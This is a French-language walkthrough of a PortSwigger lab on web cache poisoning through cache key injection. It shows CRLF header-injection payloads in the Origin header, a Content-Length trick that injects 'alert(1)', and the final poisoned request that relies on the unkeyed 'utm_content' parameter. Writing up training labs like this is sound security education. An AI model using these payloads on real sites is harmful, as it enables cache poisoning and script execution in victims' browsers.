---
icon: face-woozy
---

# Injection dans la clé de cache

### Cache key injection

{% embed url="https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection" %}

### Injection dans la clé de cache

Nous devons combiner plusieurs failles (dont **cache key injection**) pour faire exécuter **`alert(1)`** dans le navigateur de la victime. Le lab impose l’usage de l’en-tête **`Pragma: x-get-cache-key`**.

<figure><img src="../../.gitbook/assets/{BB8AEC0B-2845-4707-92E0-E0EC29FFBE3A}.png" alt=""><figcaption></figcaption></figure>

#### Reconnaissance

1\) Comportement du login

* Nous avons un panneau de connexion.
* Après login, nous sommes redirigés vers **`/login/?lang=en`**.
* Une cookie de session est ensuite définie.

<figure><img src="../../.gitbook/assets/{CFDA343D-18D9-4A4E-B201-AD2D2F448C34}.png" alt=""><figcaption></figcaption></figure>

2\) Réflexion du paramètre `lang`

* Notre entrée apparaît dans la réponse via `lang` :
  * Exemple : **`/login/?lang=HELLLOOOO`**

```bash
/login/?lang=HELLLOOOO
```

<figure><img src="../../.gitbook/assets/{17906ACC-07FB-404C-A3F6-42BF0D0407C6}.png" alt=""><figcaption></figcaption></figure>

Si nous mettons des balises HTML (ex: `<h1>`), **ça ne s’exécute pas** : il y a de l’**HTML encoding**.

<figure><img src="../../.gitbook/assets/{475BC26C-7E37-43FF-99FE-E6EA7448F512}.png" alt=""><figcaption></figcaption></figure>

#### Point d’entrée exploitable

Fichier JS cacheable : `localize.js`

```bash
/js/localize.js?lang=en&cors=0 
```

Nous remarquons un script en arrière-plan :

* **`/js/localize.js?lang=en&cors=0`**
* Réponse observée :
  * `document.cookie = 'lang=en';`

Si nous changeons `lang`, la valeur est reflétée :

* **`/js/localize.js?lang=hello&cors=0`** → le `hello` apparaît dans la réponse.

<figure><img src="../../.gitbook/assets/{7FB44CFC-718B-41C9-8590-00A0B2841462}.png" alt=""><figcaption></figcaption></figure>

### Observation de la clé de cache

Nous ajoutons :

```http
Pragma: x-get-cache-key
```

Et nous récupérons la clé :

* `X-Cache-Key: /js/localize.js?lang=en&cors=0$$`

<figure><img src="../../.gitbook/assets/{3354A351-D591-4D44-A0AB-4E95DDDAF7FA}.png" alt=""><figcaption></figcaption></figure>

Nous constatons que `cors` influence la clé, et qu’en jouant sur **Origin** + `cors`, nous pouvons faire varier ce qui entre dans la cache.

<figure><img src="../../.gitbook/assets/{6FB2F228-2C46-4DA5-81D4-9D3AF46409A0}.png" alt=""><figcaption></figcaption></figure>

### Injection d’en-têtes via retour chariot

Nous utilisons l’injection CRLF :

* `%0d%0a`

```
man ascii
```

<figure><img src="../../.gitbook/assets/image (3098).png" alt=""><figcaption></figcaption></figure>

#### 1) Test : injection de cookie

Nous envoyons :

* `Origin: hello%0d%0aSet-Cookie:%20csrfKey=a`

Résultat : la cookie est bien interprétée côté réponse.

<figure><img src="../../.gitbook/assets/{51717951-1BA3-466A-849A-AE795F6B5783}.png" alt=""><figcaption></figcaption></figure>

#### Injection de JavaScript en manipulant `Content-Length`

Nous tentons ensuite d’injecter du contenu dans la réponse avec :

* `Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)$$$$`

Dans la réponse, nous retrouvons **`alert(1)`**.

<figure><img src="../../.gitbook/assets/{66177E98-484A-472A-B58B-FADF52A67773}.png" alt=""><figcaption></figcaption></figure>

#### Construire la réponse cacheable ciblée

Pour que le serveur stocke cette version (avec `alert(1)`), la **cache key** doit correspondre à une forme qui inclut notre `Origin` injecté, par exemple :

{% code overflow="wrap" %}
```http
X-Cache-Key: /js/localize.js?lang=hello&cors=1$$origin=hello%0d%0aContent-Length: 8%0d%0a%0d%0aalert(1)
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{CE27C2CE-0BCC-4773-80C4-D26191AFA5A1}.png" alt=""><figcaption></figcaption></figure>

#### Déclenchement côté victime via un paramètre ignoré

Nous cherchons un paramètre ignoré par la cache (trouvé avec Param Miner) :

* **`utm_content`**

Nous réutilisons la cache key et nous plaçons le payload dans `utm_content` afin de faire servir la ressource empoisonnée tout en visitant `lang=en`.

Requête finale (telle que nous l’avons utilisée) :

{% code overflow="wrap" %}
```bash
GET /login?lang=en?utm_content=x%26cors=1%26x=1$$origin=x%250d%250aContent-Length:%208%250d%250a%250d%250aalert(1)$$%23 HTTP/2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{8B884C36-3E90-4DDF-8249-3CA7DAAFB044}.png" alt=""><figcaption></figcaption></figure>

Quand la victime ouvre la page en **`/login/?lang=en`** (via la redirection), le contenu empoisonné est servi depuis la cache, et **`alert(1)`** s’exécute.

<figure><img src="../../.gitbook/assets/{C2D5999F-6555-4179-B883-EC42FECE47B3}.png" alt=""><figcaption></figcaption></figure>
